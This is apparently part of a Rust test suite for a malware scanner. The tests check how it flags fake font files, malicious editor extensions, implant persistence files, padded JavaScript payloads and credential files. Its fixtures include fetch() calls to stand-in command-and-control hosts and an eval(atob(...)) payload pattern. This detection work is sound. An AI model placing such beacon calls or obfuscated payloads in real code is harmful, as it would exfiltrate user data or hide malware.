        // hashed, even when its bytes are a known file.
        let mut body = b"\x00\x01\x00\x00".to_vec();
        body.resize(usize::try_from(TRUETYPE_HASH_MAX).expect("fits") + 1, 0);
        fs::write(&big, &body).expect("write");
        let ind = Indicators {
            strong: vec!["MARKER-ALPHA".into()],
            hashes: vec![(crate::sha256::file(&big).expect("hash"), "big".into())],
            ..Indicators::default()
        };
        let walk = Walk {
            files: vec![fake.clone(), upper.clone(), real, otf, mac, big],
            ..Walk::default()
        };
        let q = Quarantine::<DryRun>::new(dir.join("q"));
        let mut v = Verdict::new();
        fonts(&walk, &ind, &mut v, &mut Sink::Dry(&q));
        let hits: Vec<&str> = v
            .findings()
            .filter(|f| f.level == crate::verdict::Level::Hit)
            .map(|f| f.message.as_str())
            .collect();
        assert_eq!(hits.len(), 2, "{hits:?}");
        assert!(hits.iter().any(|m| m
            .starts_with("font file is not a font (first bytes: 28 66 75 6e)")
            && m.ends_with("fa-solid-300.ttf")));
        assert!(hits.iter().any(|m| m.ends_with("BRAND.TTF")));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_extension_naming_campaign_infrastructure_is_review_and_names_what_matched() {
        let dir = scratch("ext-net");
        let exts = dir.join("extensions");
        put(
            &exts.join("pub.caller-1.0.0/out/main.js"),
            "fetch('http://198.51.100.7/a'); fetch('https://c2.example.test/b')\n",
        );
        // An address that only contains the campaign's is somebody else's.
        put(
            &exts.join("pub.neighbour-1.0.0/out/main.js"),
            "fetch('http://198.51.100.70/a')\n",
        );
        // Confirmed for another reason: reported once, as the hit.
        put(
            &exts.join("pub.both-1.0.0/out/main.js"),
            "var a='MARKER-ALPHA'; fetch('http://198.51.100.7/a')\n",
        );
        let ind = Indicators {
            strong: vec!["MARKER-ALPHA".into()],
            network: vec!["198.51.100.7".into(), "c2.example.test".into()],
            ..Indicators::default()
        };
        let q = Quarantine::<DryRun>::new(dir.join("q"));
        let mut v = Verdict::new();
        extensions(&[exts], &ind, &mut v, &mut Sink::Dry(&q));

        let reviews: Vec<&str> = v
            .findings()
            .filter(|f| f.level == crate::verdict::Level::Review)
            .map(|f| f.message.as_str())
            .collect();
        assert_eq!(reviews.len(), 1, "{reviews:?}");
        assert!(reviews[0].starts_with(
            "extension references campaign infrastructure (198.51.100.7 c2.example.test): "
        ));
        assert!(reviews[0].ends_with("pub.caller-1.0.0/out/main.js"));
        assert_eq!(v.hits(), 1);
        // Fresh on disk, so all three are recent: counted, and named only in
        // the report.
        assert!(v
            .findings()
            .any(|f| f.message.starts_with("3 extensions installed or updated")));
        assert!(v.entries().iter().any(
            |e| matches!(e, crate::verdict::Entry::Note(n) if n.trim() == "pub.caller-1.0.0")
        ));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_implant_that_starts_itself_comes_with_how_to_stop_it_first() {
        let dir = scratch("stop-first");
        let home = dir.join("home");
        let ioc = dir.join("ioc");
        put(
            &ioc.join("implant-paths.txt"),
            "# comment\n~/.config/systemd/user/helper's.service\n~/.config/autostart/helper.desktop\n~/.local/share/helper\n",
        );
        put(
            &home.join(".config/systemd/user/helper's.service"),
            "[Unit]\n",
        );
        put(
            &home.join(".config/autostart/helper.desktop"),
            "[Desktop Entry]\n",
        );
        put(&home.join(".local/share/helper"), "binary\n");
        let q = Quarantine::<DryRun>::new(dir.join("q"));
        let mut v = Verdict::new();
        implant_installs(
            &Indicators::default(),
            &ImplantScope {
                home: Some(&home),
                ioc_dir: &ioc,
                host: None,
            },
            &mut v,
            &mut Sink::Dry(&q),
        );
        let remedies: Vec<String> = v.findings().filter_map(|f| f.remedy.clone()).collect();
        assert_eq!(v.hits(), 3);
        // The unit: stopped by name, quoted, and before the move.
        let unit = remedies
            .iter()
            .find(|r| r.contains("systemctl"))
            .expect("unit advice");
        let lines: Vec<&str> = unit.lines().collect();
        assert_eq!(
            lines[0],
            "stop it first: systemctl --user disable --now 'helper'\\''s.service'"
        );
        assert_eq!(lines[1], "and: loginctl disable-linger \"$(whoami)\"");
        assert_eq!(lines.len(), 3, "the quarantine line comes last: {unit}");
        assert!(remedies
            .iter()
            .any(|r| r.starts_with("it will not start again once this file is quarantined")));
        // A plain file needs no stopping.
        assert!(remedies.iter().any(|r| r.lines().count() == 1));

        let agent = stop_first(Path::new("/Users/x/Library/LaunchAgents/com.helper.plist"));
        assert_eq!(
            agent,
            vec!["stop it first: launchctl bootout gui/$(id -u) '/Users/x/Library/LaunchAgents/com.helper.plist' 2>/dev/null || launchctl unload '/Users/x/Library/LaunchAgents/com.helper.plist'"]
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_declaration_file_is_not_a_build_config_and_nuxt_output_has_long_lines() {
        assert!(is_build_config("tailwind.config.ts"));
        assert!(!is_build_config("tailwind.config.d.ts"));
        assert!(!is_build_config("eslint.config.D.TS"));
        assert!(is_js_source("tailwind.config.d.ts"));

        let dir = scratch("nuxt");
        let long = format!("export default {{ a: '{}' }}\n", "x".repeat(5000));
        let generated = dir.join("app/.nuxt/eslint.config.mjs");
        let own = dir.join("app/eslint.config.mjs");
        put(&generated, &long);
        put(&own, &long);
        let q = Quarantine::<DryRun>::new(dir.join("q"));
        let mut v = Verdict::new();
        let walk = Walk {
            files: vec![generated, own.clone()],
            ..Walk::default()
        };
        build_configs(
            &walk,
            &Indicators::default(),
            OnInfectedConfig::Report,
            &mut v,
            &mut Sink::Dry(&q),
        );
        let reviewed: Vec<&Path> = v
            .findings()
            .filter(|f| f.level == crate::verdict::Level::Review)
            .filter_map(|f| f.path.as_deref())
            .collect();
        assert_eq!(reviewed, vec![own.as_path()]);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn with_no_host_a_path_from_this_machines_root_is_never_read() {
        // Under --fs-only the root is this machine's, not the disk's: an
        // implant file there is not looked for, and the line says so.
        // ADR-0069.
        let dir = scratch("no-root");
        let home = dir.join("home");
        let ioc = dir.join("ioc");
        let on_root = dir.join("tmp/0001.dat");
        put(&on_root, "binary\n");
        put(
            &ioc.join("implant-paths.txt"),
            &format!("{}\n~/.local/share/helper\n", on_root.display()),
        );
        fs::create_dir_all(&home).unwrap();
        let q = Quarantine::<DryRun>::new(dir.join("q"));
        let mut v = Verdict::new();
        implant_installs(
            &Indicators::default(),
            &ImplantScope {
                home: Some(&home),
                ioc_dir: &ioc,
                host: None,
            },
            &mut v,
            &mut Sink::Dry(&q),
        );
        assert_eq!(v.hits(), 0);
        let said: Vec<&str> = v.findings().map(|f| f.message.as_str()).collect();
        assert_eq!(
            said,
            vec!["no second-stage implant at its install paths in the home folder (--fs-only: /tmp and the process table not read)"]
        );

        // The global hooksPath is host state: not read, and not claimed absent.
        let mut v = Verdict::new();
        let _ = GitHooks::open(None, &mut v);
        let said: Vec<(crate::verdict::Level, &str)> = v
            .findings()
            .map(|f| (f.level, f.message.as_str()))
            .collect();
        assert_eq!(
            said,
            vec![(
                crate::verdict::Level::Info,
                "global core.hooksPath: skipped, --fs-only"
            )]
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_windows_implant_path_is_read_under_the_home_directory_given() {
        let home = Path::new("/mnt/backup/Users/x");
        assert_eq!(
            windows_path(home, "%LOCALAPPDATA%\\Helper\\helper.exe"),
            Some(home.join("AppData/Local/Helper/helper.exe"))
        );
        assert_eq!(
            windows_path(home, "%AppData%\\Helper"),
            Some(home.join("AppData/Roaming/Helper"))
        );
        assert_eq!(
            windows_path(home, "%USERPROFILE%\\.x"),
            Some(home.join(".x"))
        );
        // Not under a home directory: not guessed at.
        assert_eq!(windows_path(home, "%PROGRAMDATA%\\Helper"), None);
        assert_eq!(windows_path(home, "%broken"), None);
    }

    #[test]
    fn credentials_are_counted_and_named_in_the_report_and_never_read() {
        let dir = scratch("credentials");
        let home = dir.join("home");
        put(&home.join(".ssh/id_ed25519"), "PRIVATE\n");
        put(&home.join(".ssh/id_ed25519.pub"), "public\n");
        put(&home.join(".ssh/known_hosts"), "host\n");
        put(&home.join(".aws/credentials"), "[default]\n");
        put(&home.join("code/app/.env"), "TOKEN=SECRET\n");
        put(&home.join("code/app/.env.local"), "TOKEN=SECRET\n");
        put(&home.join("code/app/env.js"), "export {}\n");
        let w = crate::walk::walk(&[home.join("code")]);

        let mut v = Verdict::new();
        credentials(&w, Some(&home), &mut v);
        let said: Vec<&str> = v.findings().map(|f| f.message.as_str()).collect();
        assert_eq!(
            said[0],
            "2 private key or credential files and 2 .env files under the scanned paths."
        );
        assert!(v.findings().all(|f| f.level == crate::verdict::Level::Info));
        let notes: Vec<&str> = v
            .entries()
            .iter()
            .filter_map(|e| match e {
                crate::verdict::Entry::Note(n) => Some(n.as_str()),
                _ => None,
            })
            .collect();
        assert_eq!(notes.len(), 4);
        assert!(notes[0].ends_with(".ssh/id_ed25519"));
        assert!(!notes
            .iter()
            .any(|n| n.ends_with(".pub") || n.contains("known_hosts")));
        assert!(!format!("{:?}", v.entries()).contains("SECRET"));

        // Without a machine to read, only what is under the scanned paths.
        let mut v = Verdict::new();
        credentials(&w, None, &mut v);
        assert_eq!(
            v.findings().next().map(|f| f.message.as_str()),
            Some("0 private key or credential files and 2 .env files under the scanned paths.")
        );
        let mut v = Verdict::new();
        credentials(&Walk::default(), None, &mut v);
        assert_eq!(
            v.findings().next().map(|f| f.level),
            Some(crate::verdict::Level::Ok)
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn build_config_names_match_the_shell_glob() {
        assert!(is_build_config("postcss.config.mjs"));
        assert!(is_build_config("tailwind.config.js"));
        assert!(is_build_config("next.config.ts"));
        assert!(is_build_config("truffle.js"));
        // Not a config: a source file that merely starts with the same word.
        assert!(!is_build_config("postcssdoesnotcount.js"));
        assert!(!is_build_config("index.js"));
    }

    #[test]
    fn a_payload_in_any_javascript_source_is_confirmed_and_tooling_is_not() {
        // ADR-0058: the local check reads every .js/.ts file for a confirmed
        // indicator, as the GitHub check does, and skips detection tooling
        // judged from the scanned root, not from the absolute path.
        let dir = scratch("js-source");
        let root = dir.join("docs/code");
        let pad = " ".repeat(280);
        let route = root.join("proj/routes/admin.js");
        let jest = root.join("proj/jest.config.js");
        let clean = root.join("proj/src/index.ts");
        let tooling = root.join("proj/docs/detect.js");
        put(
            &route,
            &format!("module.exports = router;{pad}var x='MARKER-ALPHA';\n"),
        );
        put(
            &jest,
            &format!("module.exports = {{}};{pad}var x='MARKER-ALPHA';\n"),
        );
        put(&clean, "export const a = 1\n");
        put(&tooling, "const SIGNS = ['MARKER-ALPHA'];\n");
        let ind = Indicators {
            strong: vec!["MARKER-ALPHA".into()],
            ..Indicators::default()
        };
        let walk = Walk {
            files: vec![route.clone(), jest.clone(), clean, tooling],
            ..Walk::default()
        };
        let q = Quarantine::<DryRun>::new(dir.join("q"));
        let mut v = Verdict::new();
        // Each finding reaches the watcher as it is made, not at the end.
        let mut streamed: Vec<String> = Vec::new();
        project_files(
            &walk,
            &ProjectFiles {
                roots: std::slice::from_ref(&root),
                on_infected: OnInfectedConfig::Strip,
                configs_stripped: false,
                resume: None,
                sizes: None,
            },
            &ind,
            &mut v,
            &mut Sink::Dry(&q),
            &mut |pass| {
                if let Pass::Count(_, fresh) = pass {
                    streamed.extend(fresh.into_iter().map(|f| f.message));
                }
            },
        );
        assert_eq!(streamed.len(), 2, "{streamed:?}");
        assert!(v.take_fresh().is_empty(), "streamed once, not twice");
        let hits: Vec<(&str, Option<Kind>)> = v
            .findings()
            .filter(|f| f.level == crate::verdict::Level::Hit)
            .map(|f| (f.message.as_str(), f.kind))
            .collect();
        assert_eq!(
            hits,
            vec![
                (
                    format!("source file contains an indicator: {}", route.display()).as_str(),
                    Some(Kind::Config { strippable: true })
                ),
                (
                    format!("source file contains an indicator: {}", jest.display()).as_str(),
                    Some(Kind::Config { strippable: true })
                ),
            ]
        );
        assert!(is_js_source("App.JSX") && is_js_source("server.ts") && !is_js_source("app.json"));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn step_3_hashes_the_same_files_from_the_sizes_the_pass_kept() {
        // The pass opens each file once and keeps the sizes step 3 needs;
        // step 3 asks only for the files the pass never opened. The files
        // hashed must be exactly those a stat of every file would pick.
        let dir = scratch("sizes");
        let root = dir.join("tree");
        let program = |path: &Path, len: usize| {
            let mut bytes = b"\x7fELF".to_vec();
            bytes.resize(len, 7);
            fs::create_dir_all(path.parent().expect("parent")).expect("dir");
            fs::write(path, &bytes).expect("write");
        };
        let mb = 1024 * 1024;
        let under = root.join("a/under.bin");
        let edge = root.join("a/edge.bin");
        let over = root.join("a/over.bin");
        let editor = root.join(".vscode/tool.bin");
        let tooling = root.join("polinrider-scan.sh");
        program(&under, 10 * mb - 1);
        program(&edge, 10 * mb);
        program(&over, 11 * mb);
        program(&editor, 11 * mb);
        program(&tooling, 11 * mb);
        let mut files = vec![
            under,
            edge.clone(),
            over.clone(),
            editor.clone(),
            tooling.clone(),
        ];
        files.sort();
        let walk = Walk {
            files,
            ..Walk::default()
        };
        let ind = Indicators {
            weak: vec!["WEAK-SIGNAL".into()],
            hashes: vec![("0".repeat(64), "never".into())],
            ..Indicators::default()
        };
        let q = Quarantine::<DryRun>::new(dir.join("q"));
        let sizes = std::cell::RefCell::new(Sizes::default());
        project_files(
            &walk,
            &ProjectFiles {
                roots: std::slice::from_ref(&root),
                on_infected: OnInfectedConfig::Report,
                configs_stripped: false,
                resume: None,
                sizes: Some(&sizes),
            },
            &ind,
            &mut Verdict::new(),
            &mut Sink::Dry(&q),
            &mut |_| {},
        );
        // The editor file and the tooling are never opened by the pass.
        assert_eq!(sizes.borrow().unknown.len(), 2, "{:?}", sizes.borrow());
        let hashed = |sizes: Option<&Sizes>| {
            let mut v = Verdict::new();
            let mut asked = Vec::new();
            known_hashes(
                &walk,
                sizes,
                &ind,
                &mut v,
                &mut Sink::Dry(&q),
                &mut |n, of, _| {
                    asked.push((n, of));
                },
            );
            let notes: Vec<String> = v
                .entries()
                .iter()
                .filter_map(|e| match e {
                    crate::verdict::Entry::Note(n) => Some(n.clone()),
                    _ => None,
                })
                .collect();
            (asked, notes)
        };
        let (asked, notes) = hashed(Some(&sizes.borrow()));
        assert_eq!((asked.clone(), notes.clone()), hashed(None));
        assert_eq!(asked.last().map(|(_, of)| *of), Some(4), "{asked:?}");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_binary_file_is_read_no_further_than_its_first_8_kb() {
        // Read in two parts now, with the same answers as reading it whole:
        // a NUL byte in the first 8 KB means binary, and a text file is read
        // to its end.
        let dir = scratch("first-8k");
        let root = dir.join("tree");
        fs::create_dir_all(&root).expect("dir");
        let binary = root.join("image.png");
        let mut bytes = vec![b'a'; 100];
        bytes.push(0);
        bytes.resize(20_000, b'a');
        bytes.extend_from_slice(b"WEAK-SIGNAL");
        fs::write(&binary, &bytes).expect("write");
        let text = root.join("notes.txt");
        let mut long = "x".repeat(900 * 1024);
        long.push_str("WEAK-SIGNAL\n");
        fs::write(&text, long).expect("write");
        let walk = Walk {
            files: vec![binary, text.clone()],
            ..Walk::default()
        };
        let ind = Indicators {
            weak: vec!["WEAK-SIGNAL".into()],
            ..Indicators::default()
        };
        let q = Quarantine::<DryRun>::new(dir.join("q"));
        let mut v = Verdict::new();
        project_files(
            &walk,
            &ProjectFiles {
                roots: std::slice::from_ref(&root),
                on_infected: OnInfectedConfig::Report,
                configs_stripped: false,
                resume: None,
                sizes: None,
            },
            &ind,
            &mut v,
            &mut Sink::Dry(&q),
            &mut |_| {},
        );
        let reviewed: Vec<&Path> = v
            .findings()
            .filter(|f| f.level == crate::verdict::Level::Review)
            .filter_map(|f| f.path.as_deref())
            .collect();
        assert_eq!(reviewed, vec![text.as_path()]);
        let mut file = fs::File::open(&walk.files[0]).expect("open");
        assert_eq!(read_text(&mut file), None);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_pass_saves_its_place_and_a_continued_one_skips_what_was_read() {
        // Paths only: a file that cannot be read is passed over, so the
        // positions and the save points are all this tests.
        let root = PathBuf::from("/nonexistent-polinrider-pass");
        let files: Vec<PathBuf> = (0..12_000)
            .map(|i| root.join(format!("{i:05}.js")))
            .collect();
        let walk = Walk {
            files: files.clone(),
            ..Walk::default()
        };
        let ind =
            Indicators::load(&PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("ioc")).expect("ioc");
        let q = Quarantine::<DryRun>::new(root.join("q"));
        let run = |resume: Option<&crate::progress::Resume>| {
            let mut saves = Vec::new();
            let mut v = Verdict::new();
            let skipped = project_files(
                &walk,
                &ProjectFiles {
                    roots: std::slice::from_ref(&root),
                    on_infected: OnInfectedConfig::Report,
                    configs_stripped: false,
                    resume,
                    sizes: None,
                },
                &ind,
                &mut v,
                &mut Sink::Dry(&q),
                &mut |pass| {
                    if let Pass::Save { n, at, .. } = pass {
                        saves.push((n, at.to_path_buf()));
                    }
                },
            );
            (saves, skipped)
        };
        let (saves, skipped) = run(None);
        // Every 5,000 files, naming the file not yet gone through.
        assert_eq!(
            saves,
            vec![
                (5_000, root.join("05000.js")),
                (10_000, root.join("10000.js"))
            ]
        );
        assert_eq!(skipped, crate::progress::Skipped::default());

        let resume = crate::progress::Resume {
            from: root.join("05000.js"),
            reread: vec![root.join("00010.js"), root.join("07000.js")],
        };
        let (saves, skipped) = run(Some(&resume));
        // Before the save point, only the file that had a finding is gone
        // through again; the one after it would be read anyway.
        assert_eq!(
            skipped,
            crate::progress::Skipped {
                skipped: 4_999,
                reread: 1
            }
        );
        // Positions are the walk's, so a continued pass saves where the
        // first one would have.
        assert_eq!(saves.len(), 2);
    }

    #[test]
    fn only_a_large_file_that_starts_like_a_program_is_hashed() {
        // ADR-0059: equal hashes mean equal bytes, so a file that does not
        // start like the programs on the list cannot match one of them.
        for program in [
            &b"\x7fELF\x02\x01"[..],
            b"\xcf\xfa\xed\xfe",
            b"\xfe\xed\xfa\xcf",
            b"\xca\xfe\xba\xbe",
            b"\xbe\xba\xfe\xca",
            b"MZ\x90\x00",
        ] {
            assert!(starts_like_program(program), "{program:?}");
        }
        for other in [
            &b"\x00\x00\x00\x18ftypmp42"[..],
            b"PK\x03\x04",
            b"%PDF",
            b"\x1f\x8b\x08\x00",
            b"",
            b"M",
        ] {
            assert!(!starts_like_program(other), "{other:?}");
        }

        let dir = scratch("sweep");
        let program = dir.join("Apps/renamed-tool");
        let video = dir.join("Media/holiday.mp4");
        let mut bytes = b"\x7fELF".to_vec();
        bytes.resize(11 * 1024 * 1024, 7);
        fs::create_dir_all(program.parent().expect("parent")).expect("dir");
        fs::write(&program, &bytes).expect("write");
        let mut movie = b"\x00\x00\x00\x18ftypmp42".to_vec();
        movie.resize(11 * 1024 * 1024, 7);
        fs::create_dir_all(video.parent().expect("parent")).expect("dir");
        fs::write(&video, &movie).expect("write");
        let ind = Indicators {
            strong: vec!["MARKER-ALPHA".into()],
            hashes: vec![(
                crate::sha256::file(&program).expect("hash"),
                "fixture".into(),
            )],
            ..Indicators::default()
        };
        let walk = Walk {
            files: vec![program.clone(), video],
            ..Walk::default()
        };
        let q = Quarantine::<DryRun>::new(dir.join("q"));
        let mut v = Verdict::new();
        let mut asked: Vec<(usize, usize)> = Vec::new();
        known_hashes(
            &walk,
            None,
            &ind,
            &mut v,
            &mut Sink::Dry(&q),
            &mut |n, of, _| {
                asked.push((n, of));
            },
        );
        assert_eq!(
            asked,
            vec![(0, 1), (1, 1)],
            "one file hashed, the video passed over"
        );
        assert_eq!(v.hits(), 1);
        assert!(v.entries().iter().any(|e| matches!(e, crate::verdict::Entry::Note(n)
            if n.starts_with("Hashed 1 of the 2 files of 10 MB to 300 MB: the ones that start like a program."))));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_long_flat_config_is_not_a_payload_without_a_tell() {
        // Flat configs legitimately open with `export default [` and run long.
        // Length alone must not flag, or every large config is a finding.
        let ordinary = (0..200)
            .map(|i| format!("  rule{i},"))
            .collect::<Vec<_>>()
            .join("\n");
        assert!(!looks_like_payload(&ordinary));
        assert!(looks_like_payload("const x = eval(atob('...'))"));
        assert!(looks_like_payload(&format!(
            "const p = '{}'",
            "A".repeat(600)
        )));
    }
}
